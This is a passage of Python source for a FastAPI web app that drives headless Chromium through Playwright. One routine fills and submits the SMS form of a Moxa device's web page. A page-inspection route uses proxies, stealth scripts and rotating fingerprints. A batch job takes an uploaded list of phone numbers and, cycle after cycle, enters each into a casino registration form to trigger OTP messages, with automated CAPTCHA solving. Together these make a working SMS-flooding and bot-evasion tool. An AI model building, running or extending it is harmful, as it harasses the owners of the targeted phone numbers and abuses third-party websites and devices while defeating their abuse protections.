            for sel in ['input[name="PhoneNumber"]', 'input[name="PhoneNo"]', 'input[name="Phone"]', 'input[name*="phone" i]', 'input[type="text"]']:
                el = await page.query_selector(sel)
                if el and await el.is_visible():
                    await el.click()
                    await page.keyboard.type(phone, delay=100) # كتابة بشرية
                    phone_filled = True
                    break
            if not phone_filled:
                res["reason"] = "Phone field not found"
                await browser.close()
                return res
                
            # 4. ملء نص الرسالة
            msg_filled = False
            for sel in ['textarea[name="Message"]', 'textarea[name="Content"]', 'textarea[name="SMSContent"]', 'textarea', 'input[name="Message"]']:
                el = await page.query_selector(sel)
                if el and await el.is_visible():
                    await el.click()
                    await page.keyboard.type(msg, delay=50) # كتابة بشرية
                    msg_filled = True
                    break
            if not msg_filled:
                res["reason"] = "Message field not found"
                await browser.close()
                return res
                
            # 5. الضغط على إرسال
            send_clicked = False
            for sel in ['input[name="Submit"]', 'input[type="submit"]', 'button:has-text("Send")', 'input[value*="Send" i]']:
                el = await page.query_selector(sel)
                if el and await el.is_visible():
                    await el.click()
                    send_clicked = True
                    break
            if not send_clicked:
                res["reason"] = "Send button not found"
                await browser.close()
                return res
            
            # 6. التحقق من النجاح
            await page.wait_for_load_state("networkidle", timeout=timeout)
            await page.wait_for_timeout(2000)
            
            new_content = await page.content()
            # أجهزة Moxa عادة تظهر رسالة نجاح أو تعيد التوجيه
            if "success" in new_content.lower() or "sent" in new_content.lower() or "manualSMS.asp" in page.url:
                res["status"] = "success"
                res["reason"] = "SMS Sent"
            else:
                res["reason"] = "Unknown response after send"
                
            await browser.close()
    except Exception as e:
        res["reason"] = str(e)[:100]
    return res

# ================= ROUTES CASINO & INSPECT =================
def _parse_proxy(proxy_str):
    if not proxy_str: return None
    proxy_str = proxy_str.strip()
    if "://" not in proxy_str: proxy_str = "http://" + proxy_str
    p = urlparse(proxy_str)
    server = f"{p.scheme}://{p.hostname}:{p.port}" if p.port else f"{p.scheme}://{p.hostname}"
    d = {"server": server}
    if p.username and p.password: d["username"], d["password"] = p.username, p.password
    return d

@app.get("/inspect", response_class=HTMLResponse)
async def inspect(url: str = "", proxy: str = ""):
    url = url.strip()
    if not url.startswith(("http://", "https://")): url = "https://" + url if not url.startswith("//") else "https:" + url
    try:
        async with async_playwright() as p:
            launch_args = {"headless": True, "args": ["--disable-blink-features=AutomationControlled", "--no-sandbox", "--disable-dev-shm-usage", "--disable-gpu"]}
            ps = _parse_proxy(proxy)
            if ps: launch_args["proxy"] = ps
            browser = await p.chromium.launch(**launch_args)
            try:
                fp = get_fingerprint()
                ctx = await browser.new_context(user_agent=fp["user_agent"], viewport=fp["viewport"], locale=fp["locale"], timezone_id=fp["timezone"])
                await ctx.add_init_script(STEALTH_JS)
                page = await ctx.new_page()
                await page.goto(url, wait_until="domcontentloaded", timeout=45000)
                await page.wait_for_timeout(3000)
                info = await page.evaluate("""() => {
                    const v = el => !!(el.offsetWidth || el.offsetHeight);
                    return {title: document.title, url: location.href, inputs: [...document.querySelectorAll('input, button, select, textarea')].filter(v).map(el => ({tag: el.tagName.toLowerCase(), type: el.type||'', name: el.name||'', id: el.id||'', placeholder: el.placeholder||'', text: (el.innerText||'').trim().slice(0,80), aria: el.getAttribute('aria-label')||''}))};
                }""")
                shot = await page.screenshot()
                info["screenshot_b64"] = base64.b64encode(shot).decode()
                rows = "".join(f"<tr><td>{i+1}</td><td>{f['tag']}</td><td>{f['type']}</td><td>{f['name']}</td><td>{f['id']}</td><td>{f['placeholder']}</td><td>{f['text']}</td><td>{f['aria']}</td></tr>" for i, f in enumerate(info["inputs"]))
                return f"""<!DOCTYPE html><html dir="rtl"><head><meta charset="utf-8"><title>Inspect</title><style>body{{font-family:system-ui;background:#0f172a;color:#e2e8f0;padding:24px;max-width:1100px;margin:auto}}h1,h2{{color:#38bdf8}}table{{width:100%;border-collapse:collapse;font-size:12px;margin:12px 0}}th,td{{padding:6px;border-bottom:1px solid #334155;text-align:right}}th{{color:#38bdf8}}code{{background:#1e293b;padding:2px 6px;border-radius:4px}}</style></head><body><h1>🕵️ نتيجة الفحص</h1><p><b>URL:</b> <code>{info['url']}</code></p><p><b>Title:</b> <code>{info['title']}</code></p><img src="data:image/png;base64,{info['screenshot_b64']}" style="max-width:100%;border-radius:8px"><h2>🔍 الحقول والأزرار ({len(info['inputs'])})</h2><table><thead><tr><th>#</th><th>tag</th><th>type</th><th>name</th><th>id</th><th>placeholder</th><th>text</th><th>aria</th></tr></thead><tbody>{rows}</tbody></table><p><a href="/">← رجوع للوحة</a></p></body></html>"""
            finally:
                await browser.close()
    except Exception as e:
        return f"""<!DOCTYPE html><html dir="rtl"><head><meta charset="utf-8"><title>Error</title><style>body{{font-family:system-ui;background:#0f172a;color:#f87171;padding:40px;max-width:800px;margin:auto}}pre{{background:#1e293b;padding:20px;border-radius:10px;border:1px solid #ef4444;color:#e2e8f0;white-space:pre-wrap;word-wrap:break-word}}a{{color:#38bdf8;text-decoration:none}}</style></head><body><h1>❌ فشل الاتصال</h1><pre dir="ltr" style="text-align:left">{str(e)[:1000]}</pre><p><a href="/">← العودة للوحة التحكم</a></p></body></html>"""

@app.post("/start")
async def start(file: UploadFile = File(...), country_code: str = Form(...), cycles: int = Form(...), delay: int = Form(...), base_url: str = Form(...), proxy_url: str = Form(None)):
    raw = await file.read()
    phones = list(dict.fromkeys([ln.strip() for ln in raw.decode("utf-8", errors="ignore").splitlines() if ln.strip() and not ln.startswith("#")]))
    if not phones: raise HTTPException(400, "الملف فارغ")
    job_id = str(uuid.uuid4())[:8]
    JOBS[job_id] = {"status": "queued", "total": len(phones)*cycles, "done": 0, "results": []}
    asyncio.create_task(run_job(job_id, phones, country_code, cycles, delay, base_url, proxy_url))
    return {"job_id": job_id, "total": len(phones)*cycles}

@app.get("/status/{job_id}")
async def status(job_id: str):
    if job_id not in JOBS: raise HTTPException(404)
    return JOBS[job_id]

async def run_job(job_id, phones, country_code, cycles, delay, base_url, proxy_url):
    job = JOBS[job_id]; job["status"] = "running"
    solver = CaptchaSolver(TWOCAPTCHA_API_KEY)
    reg_url = f"{base_url.rstrip('/')}/en/registration?type=fast&bonus=CASINO&currency=ILS"
    try:
        async with async_playwright() as p:
            args = {"headless": True, "args": ["--no-sandbox", "--disable-dev-shm-usage"]}
            ps = _parse_proxy(proxy_url)
            if ps: args["proxy"] = ps
            browser = await p.chromium.launch(**args)
            try:
                for cycle in range(1, cycles + 1):
                    for phone in phones:
                        if job["status"] == "stopped": return
                        res = await run_one(browser, solver, phone, country_code, reg_url, cycle, job_id)
                        job["results"].append(res); job["done"] += 1
                        await asyncio.sleep(delay)
            finally: await browser.close()
        job["status"] = "completed"
    except Exception as e:
        job["status"] = "error"
        job["results"].append({"phone": "PROXY_ERROR", "status": "failed", "reason": str(e)[:150]})

async def run_one(browser, solver, phone, country_code, reg_url, cycle, job_id):
    fp = get_fingerprint()
    ctx = await browser.new_context(user_agent=fp["user_agent"], viewport=fp["viewport"], locale=fp["locale"], timezone_id=fp["timezone"])
    res = {"phone": phone, "cycle": cycle, "status": "failed", "reason": ""}
    try:
        await ctx.add_init_script(STEALTH_JS)
        page = await ctx.new_page()
        await page.goto(reg_url, wait_until="domcontentloaded", timeout=45000)
        await page.wait_for_timeout(2500)
        for sel in ['input[type="tel"]', 'input[name*="phone" i]']:
            el = await page.query_selector(sel)
            if el: await el.fill(f"{country_code}{phone}"); break
        try:
            await page.wait_for_selector('input[name*="code" i], input[type="number"]', timeout=15000)
            res["status"] = "otp_pending"
        except: res["reason"] = "no OTP field"
    except Exception as e: res["reason"] = str(e)[:100]
    finally: await ctx.close()
    return res

if __name__ == "__main__":
    import uvicorn
    uvicorn.run(app, host="0.0.0.0", port=int(os.getenv("PORT", "8000")))
